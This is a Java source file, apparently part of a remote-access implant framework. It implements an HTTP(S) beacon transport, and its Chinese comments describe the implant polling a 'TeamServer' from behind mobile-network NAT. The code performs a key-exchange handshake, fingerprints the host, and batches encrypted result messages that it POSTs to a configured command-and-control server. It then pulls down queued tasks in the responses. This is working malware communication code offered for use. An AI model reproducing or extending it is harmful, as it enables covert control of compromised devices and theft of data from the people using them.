package yj;

import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.ArrayList;
import java.util.LinkedList;
import java.util.List;
import java.util.Map;

/**
 * HTTP(S) 轮询传输（beacon 模式）。
 *
 * 为什么 beacon 只能用拉模式
 *   服务端没有植入体的可寻址入口——移动网络下植入体在 NAT 后面，
 *   公网地址不固定，端口也不通。所以只能由植入体定时 POST 上来取任务。
 *   服务端 TeamServer.send() 对 http 传输走 outbox 排队，等下一次 POLL
 *   时随响应一起带下来（见 core.py 的 send/drain_outbox）。
 *
 * send() 与 roundtrip() 的分工
 *   协议里 PONG / RESULT 这类上行消息都通过 send() 发出。TCP 下 send 是
 *   直接写 socket；HTTP 下没有持久连接，只能把信封压进 sendQueue，
 *   等下一次 roundtrip() 一次性 POST 上去。这样调用方无需感知传输差异。
 *
 * 握手走独立端点 /__yj_hs
 *   HTTP 是无状态的，如果每次轮询都重算 X25519 会有 3~8ms 开销且序号
 *   会重置。握手一次、之后用 X-Yj-Session 头 + AEAD 序号复用会话通道。
 */
public final class HttpTransport implements Agent.Transport {

    private Proto.Channel ch;
    private String base;
    private String sessionId;
    private final LinkedList<byte[]> sendQueue = new LinkedList<byte[]>();

    @Override
    public void connect() throws Exception {
        byte[] serverPub = Crypto.unhex(Cfg.SERVER_PUB_HEX);
        byte[] buildId = Crypto.unhex(Cfg.BUILD_ID_HEX);
        byte[] psk = Proto.derivePsk(serverPub, Crypto.unhex(Cfg.BUILD_TOKEN_HEX));

        String scheme = "https".equals(Cfg.TRANSPORT) ? "https" : "http";
        base = scheme + "://" + Cfg.HOST + ":" + Cfg.PORT;

        byte[] hostUid = Recon.hostUid();
        byte[] p256 = (Cfg.SERVER_P256_PUB_HEX != null && Cfg.SERVER_P256_PUB_HEX.length() > 0)
                ? Crypto.unhex(Cfg.SERVER_P256_PUB_HEX) : null;
        Proto.Hello hello = (p256 != null)
                ? Proto.clientHelloV4(p256, buildId, hostUid)
                : Proto.clientHello(serverPub, buildId, hostUid);
        byte[] ack = post("/__yj_hs", hello.packet, null);
        if (ack == null || ack.length != Proto.ackLenFor(hello.ver)) {
            throw new java.io.IOException("HTTP 握手失败");
        }
        ch = (p256 != null) ? Proto.clientFinishV4(p256, hello, ack, psk) : Proto.clientFinish(serverPub, hello, ack, psk);
        sessionId = Proto.sessionIdFor(buildId, hostUid);
    }

    private byte[] post(String path, byte[] body, String sid) throws Exception {
        HttpURLConnection c = null;
        try {
            c = (HttpURLConnection) new URL(base + path).openConnection();
            c.setRequestMethod("POST");
            c.setDoOutput(true);
            c.setConnectTimeout(Cfg.CONNECT_TIMEOUT_MS);
            c.setReadTimeout(Cfg.READ_TIMEOUT_MS);
            c.setRequestProperty("Content-Type", "application/octet-stream");
            c.setRequestProperty("User-Agent", Cfg.USER_AGENT);
            c.setRequestProperty("Cache-Control", "no-store");
            if (sid != null) c.setRequestProperty("X-Yj-Session", sid);
            c.setFixedLengthStreamingMode(body.length);
            OutputStream os = c.getOutputStream();
            os.write(body);
            os.flush();
            os.close();

            int code = c.getResponseCode();
            if (code != 200) return null;
            InputStream is = c.getInputStream();
            ByteArrayOutputStream buf = new ByteArrayOutputStream();
            byte[] tmp = new byte[16384];
            int n;
            while ((n = is.read(tmp)) > 0) buf.write(tmp, 0, n);
            is.close();
            return buf.toByteArray();
        } finally {
            if (c != null) c.disconnect();
        }
    }

    /** 只入队，等下一次 roundtrip 一起发。 */
    @Override
    public void send(byte[] envelope) {
        synchronized (sendQueue) {
            sendQueue.add(envelope);
            if (sendQueue.size() > 512) sendQueue.removeFirst();
        }
    }

    /** beacon 模式没有服务端主动推送，readEnvelope 不可用。 */
    @Override
    public Map<Object, Object> readEnvelope() {
        return null;
    }

    /**
     * 一轮往返：把 sendQueue 里的信封 + 本次 payload 拼成一条 blob POST 上去。
     * 服务端 handle_request 会用 FrameReader 逐帧解密，所以多帧拼接是合法的。
     */
    @Override
    public List<Map<Object, Object>> roundtrip(byte[] envelope) throws Exception {
        if (ch == null) throw new java.io.IOException("未握手");
        ByteArrayOutputStream blob = new ByteArrayOutputStream();
        synchronized (sendQueue) {
            while (!sendQueue.isEmpty()) {
                byte[] one = ch.seal(sendQueue.removeFirst());
                blob.write(one, 0, one.length);
            }
        }
        if (envelope != null) {
            byte[] one = ch.seal(envelope);
            blob.write(one, 0, one.length);
        }

        List<Map<Object, Object>> out = new ArrayList<Map<Object, Object>>();
        byte[] resp = post(Cfg.URI_POLL, blob.toByteArray(), sessionId);
        if (resp == null || resp.length == 0) return out;

        Proto.FrameReader fr = new Proto.FrameReader();
        for (byte[] sealed : fr.feed(resp)) {
            try {
                out.add(Proto.parseEnvelope(ch.open(sealed)));
            } catch (Proto.CodecException e) {
                // 跳过损坏帧
            }
        }
        return out;
    }
}
